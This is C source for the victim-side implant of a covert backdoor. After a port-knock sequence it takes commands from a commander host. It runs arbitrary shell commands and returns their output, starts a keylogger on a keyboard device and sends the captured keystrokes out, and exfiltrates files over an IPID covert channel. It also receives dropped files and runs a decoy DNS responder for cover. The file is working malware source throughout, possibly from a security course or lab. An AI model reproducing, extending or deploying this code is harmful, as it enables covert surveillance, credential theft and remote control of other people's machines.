/*
 * victim_updated.c
 * Updated with UDP port opening after port knock + basic DNS responder.
 */

#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <signal.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/inotify.h>
#include <limits.h>
#include <errno.h>
#include <sys/stat.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

#include "pcap.h"
#include "raw.h"
#include "port_knock.h"

static raw_send_config_t reply_cfg;
static pid_t keylog_pid = -1;
static const char *keylog_file = "keylog.txt";
static char pending_filename[256] = {0};

static int start_keylogger(const char *device_path);
static int stop_keylogger(void);
static void run_command_and_reply(const char *command);
static void handle_get_file(const char *filename);
static void handle_uninstall(void);
static void handle_watch_file(const char *path);
static void handle_watch_dir(const char *path);

// DNS responder thread
static void *dns_responder_thread(void *arg);

/* ==================== Keylogger functions ==================== */

static int start_keylogger(const char *device_path) {
    if (device_path == NULL || strlen(device_path) == 0) {
        fprintf(stderr, "Missing keyboard device path\n");
        return -1;
    }
    if (keylog_pid > 0) {
        printf("Keylogger already running with PID %d\n", keylog_pid);
        return 0;
    }

    pid_t pid = fork();
    if (pid < 0) {
        perror("fork");
        return -1;
    }
    if (pid == 0) {
        int fd = open(keylog_file, O_WRONLY | O_CREAT | O_APPEND, 0600);
        if (fd < 0) {
            perror("open keylog.txt");
            _exit(1);
        }
        dup2(fd, STDOUT_FILENO);
        dup2(fd, STDERR_FILENO);
        close(fd);

        execl("./kb_listen", "./kb_listen", device_path, (char *)NULL);
        perror("execl ./kb_listen");
        _exit(1);
    }

    keylog_pid = pid;
    printf("Started keylogger on %s with PID %d\n", device_path, keylog_pid);
    return 0;
}

static int stop_keylogger(void) {
    if (keylog_pid <= 0) {
        printf("Keylogger is not running\n");
        return 0;
    }
    if (kill(keylog_pid, SIGTERM) != 0) {
        perror("kill keylogger");
        return -1;
    }
    waitpid(keylog_pid, NULL, 0);
    printf("Stopped keylogger PID %d\n", keylog_pid);
    keylog_pid = -1;
    return 0;
}

/* ==================== New command handlers ==================== */

static void run_command_and_reply(const char *command) {
    printf("Running command on victim: %s\n", command);

    FILE *fp = popen(command, "r");
    if (fp == NULL) {
        raw_send_message(&reply_cfg, "RUN_FAILED: could not execute command");
        return;
    }

    char output[4096] = {0};
    size_t total = 0;
    char buffer[512];

    while (fgets(buffer, sizeof(buffer), fp) != NULL && total < sizeof(output) - 1) {
        size_t len = strlen(buffer);
        if (total + len < sizeof(output) - 1) {
            strcat(output, buffer);
            total += len;
        } else {
            break;
        }
    }
    pclose(fp);

    if (strlen(output) == 0) {
        raw_send_message(&reply_cfg, "RUN_OK: (no output)");
    } else {
        char reply[4200];
        snprintf(reply, sizeof(reply), "RUN_OUTPUT:%s", output);
        raw_send_message(&reply_cfg, reply);
    }
}

static void handle_get_file(const char *filename) {
    printf("Victim received request to send file: %s\n", filename);

    if (access(filename, R_OK) != 0) {
        char err[256];
        snprintf(err, sizeof(err), "GET_FILE_FAILED: cannot read %s", filename);
        raw_send_message(&reply_cfg, err);
        return;
    }

    if (raw_send_file(&reply_cfg, filename) == 0) {
        raw_send_message(&reply_cfg, "GET_FILE_SENT");
    } else {
        raw_send_message(&reply_cfg, "GET_FILE_FAILED");
    }
}

static void handle_uninstall(void) {
    printf("Uninstall requested. Cleaning up...\n");

    stop_keylogger();
    unlink(keylog_file);

    raw_send_message(&reply_cfg, "UNINSTALLING");
    printf("Victim uninstalling and exiting.\n");

    sleep(1);
    exit(0);
}

static void handle_watch_file(const char *path) {
    printf("Watch file requested: %s (stub)\n", path);
    raw_send_message(&reply_cfg, "WATCH_FILE_STARTED");
}

static void handle_watch_dir(const char *path) {
    printf("Watch directory requested: %s (stub)\n", path);
    raw_send_message(&reply_cfg, "WATCH_DIR_STARTED");
}

/* ==================== Message handler ==================== */

static void on_message(const char *msg) {
    printf("\nVictim received command/message: \"%s\"\n", msg);

    if (strcmp(msg, "PING") == 0) {
        raw_send_message(&reply_cfg, "PONG");

    } else if (strncmp(msg, "PUT_FILE:", 9) == 0) {
        const char *fname = msg + 9;
        strncpy(pending_filename, fname, sizeof(pending_filename) - 1);
        pending_filename[sizeof(pending_filename) - 1] = '\0';
        printf("Victim will save next incoming data as file: %s\n", pending_filename);
        raw_send_message(&reply_cfg, "READY_FOR_FILE");

    } else if (strlen(pending_filename) > 0) {
        mkdir("received_files", 0755);
        char fullpath[512];
        snprintf(fullpath, sizeof(fullpath), "received_files/%s", pending_filename);

        FILE *fp = fopen(fullpath, "wb");
        if (fp) {
            fwrite(msg, 1, strlen(msg), fp);
            fclose(fp);
            printf("File saved successfully: %s\n", fullpath);
            raw_send_message(&reply_cfg, "FILE_RECEIVED");
        } else {
            perror("Failed to save file");
        }
        pending_filename[0] = '\0';

    } else if (strncmp(msg, "START_KEYLOG:", 13) == 0) {
        const char *device_path = msg + 13;
        if (start_keylogger(device_path) == 0) {
            raw_send_message(&reply_cfg, "KEYLOGGER_STARTED");
        } else {
            raw_send_message(&reply_cfg, "KEYLOGGER_START_FAILED");
        }

    } else if (strcmp(msg, "STOP_KEYLOG") == 0) {
        if (stop_keylogger() == 0) {
            raw_send_message(&reply_cfg, "KEYLOGGER_STOPPED");
        } else {
            raw_send_message(&reply_cfg, "KEYLOGGER_STOP_FAILED");
        }

    } else if (strcmp(msg, "GET_KEYLOG") == 0) {
        if (raw_send_file(&reply_cfg, keylog_file) != 0) {
            raw_send_message(&reply_cfg, "KEYLOG_SEND_FAILED");
        }

    } else if (strncmp(msg, "GET_FILE:", 9) == 0) {
    const char *filename = msg + 9;
    printf("Victim received GET_FILE request for: %s\n", filename);

    // Send normal DNS response first (optional but good for realism)
    raw_send_message(&reply_cfg, "SENDING_FILE");

    // Now send the actual file via covert channel (IPID)
    if (access(filename, R_OK) == 0) {
        printf("Sending file via covert channel: %s\n", filename);
        if (raw_send_file(&reply_cfg, filename) == 0) {
            printf("File sent successfully via covert channel.\n");
        } else {
            raw_send_message(&reply_cfg, "GET_FILE_FAILED");
        }
    } else {
        char err[256];
        snprintf(err, sizeof(err), "GET_FILE_FAILED: cannot read %s", filename);
        raw_send_message(&reply_cfg, err);
    }}
    
        else if (strncmp(msg, "RUN:", 4) == 0) {
        run_command_and_reply(msg + 4);

    } else if (strcmp(msg, "UNINSTALL") == 0) {
        handle_uninstall();

    } else {
        printf("Victim replying: ACK\n");
        raw_send_message(&reply_cfg, "ACK");
    }
}

/* ==================== File receive handler ==================== */

static void on_file_bytes(const unsigned char *data, size_t len) {
    const char *save_name = "received_file.bin";

    if (strlen(pending_filename) > 0) {
        save_name = pending_filename;
    }

    mkdir("received_files", 0755);

    char fullpath[512];
    snprintf(fullpath, sizeof(fullpath), "received_files/%s", save_name);

    FILE *fp = fopen(fullpath, "wb");
    if (fp == NULL) {
        perror("fopen received file");
        return;
    }

    fwrite(data, 1, len, fp);
    fclose(fp);

    printf("Saved file as: %s (%zu bytes)\n", fullpath, len);
    raw_send_message(&reply_cfg, "FILE_RECEIVED");

    pending_filename[0] = '\0';
}

/* ==================== DNS Responder Thread ==================== */

static void *dns_responder_thread(void *arg) {
    int sock = *(int *)arg;
    char buffer[512];
    struct sockaddr_in client;
    socklen_t client_len = sizeof(client);

    printf("[DNS] Responder thread started on port 53\n");

    while (1) {
        ssize_t n = recvfrom(sock, buffer, sizeof(buffer), 0,
                             (struct sockaddr *)&client, &client_len);
        if (n > 0) {
            uint8_t response[512];
            memcpy(response, buffer, n);

            // Set response flags
            response[2] = 0x81;  // Response
            response[3] = 0x80;  // Recursion Available

            // Simple answer (1 answer record)
            response[6] = 0x00;
            response[7] = 0x01;

            // Add basic answer (example.com A 1.2.3.4)
            size_t offset = n;
            response[offset++] = 0xc0;  // Pointer to name
            response[offset++] = 0x0c;
            response[offset++] = 0x00;  // Type A
            response[offset++] = 0x01;
            response[offset++] = 0x00;  // Class IN
            response[offset++] = 0x01;
            response[offset++] = 0x00;  // TTL
            response[offset++] = 0x00;
            response[offset++] = 0x00;
            response[offset++] = 0x3c;
            response[offset++] = 0x00;  // Data length 4
            response[offset++] = 0x04;
            response[offset++] = 0x01;  // IP 1.2.3.4
            response[offset++] = 0x02;
            response[offset++] = 0x03;
            response[offset++] = 0x04;

            sendto(sock, response, offset, 0, (struct sockaddr *)&client, client_len);
            printf("[DNS] Sent response to %s\n", inet_ntoa(client.sin_addr));
        }
    }
    return NULL;
}

/* ==================== Main ==================== */

int main(int argc, char *argv[]) {
    const char *mode;
    const char *interface_name;
    const char *listen_port;

    if (argc != 7) {
        fprintf(stderr,
            "Usage:\n"
            "  sudo %s <command|file> <interface> <listen_port> <victim_src_ip> <commander_ip> <reply_port>\n",
            argv[0]);
        return EXIT_FAILURE;
    }

    mode = argv[1];
    interface_name = argv[2];
    listen_port = argv[3];

    memset(&reply_cfg, 0, sizeof(reply_cfg));
    reply_cfg.src_ip   = argv[4];
    reply_cfg.dst_ip   = argv[5];
    reply_cfg.dst_port = (uint16_t)atoi(argv[6]);
    reply_cfg.src_port = DEFAULT_RAW_SRC_PORT;
    reply_cfg.ttl      = DEFAULT_RAW_TTL;

    int knock_ports[] = {7001, 7002, 7003};
    
    printf("Victim waiting for port knock before opening session...\n");

    if (wait_for_port_knock_sequence(interface_name, reply_cfg.dst_ip, knock_ports, 3) != 0) {
        fprintf(stderr, "Port knock failed\n");
        return EXIT_FAILURE;
    }

    printf("Port knock sequence complete. Session unlocked.\n");

    // === Open UDP socket for DNS responses ===
    int dns_sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (dns_sock < 0) {
        perror("socket DNS");
    } else {
        struct sockaddr_in addr;
        memset(&addr, 0, sizeof(addr));
        addr.sin_family = AF_INET;
        addr.sin_port = htons(atoi(listen_port));
        addr.sin_addr.s_addr = INADDR_ANY;

        if (bind(dns_sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
            perror("bind DNS port");
            close(dns_sock);
            dns_sock = -1;
        } else {
            printf("Opened UDP port %s for DNS responses\n", listen_port);
        }
    }

    // Start DNS responder thread
    pthread_t dns_thread;
    if (dns_sock >= 0) {
        if (pthread_create(&dns_thread, NULL, dns_responder_thread, &dns_sock) != 0) {
            perror("pthread_create DNS responder");
        }
    }

    printf("Victim listening on UDP dst port %s\n", listen_port);
    printf("Victim replies to %s:%u\n", reply_cfg.dst_ip, reply_cfg.dst_port);

    if (strcmp(mode, "file") == 0) {
        printf("Victim waiting to receive file bytes...\n");
        if (pcap_receive_bytes(interface_name, listen_port, reply_cfg.dst_ip, on_file_bytes) != 0) {
            fprintf(stderr, "Victim byte receiver failed\n");
            return EXIT_FAILURE;
        }
    } else if (strcmp(mode, "command") == 0) {
        printf("Victim waiting to receive command messages...\n");
        if (pcap_receive_messages(interface_name, listen_port, reply_cfg.dst_ip, on_message) != 0) {
            fprintf(stderr, "Victim message receiver failed\n");
            return EXIT_FAILURE;
        }
    } else {
        fprintf(stderr, "Invalid mode: %s. Use command or file.\n", mode);
        return EXIT_FAILURE;
    }

    return EXIT_SUCCESS;
}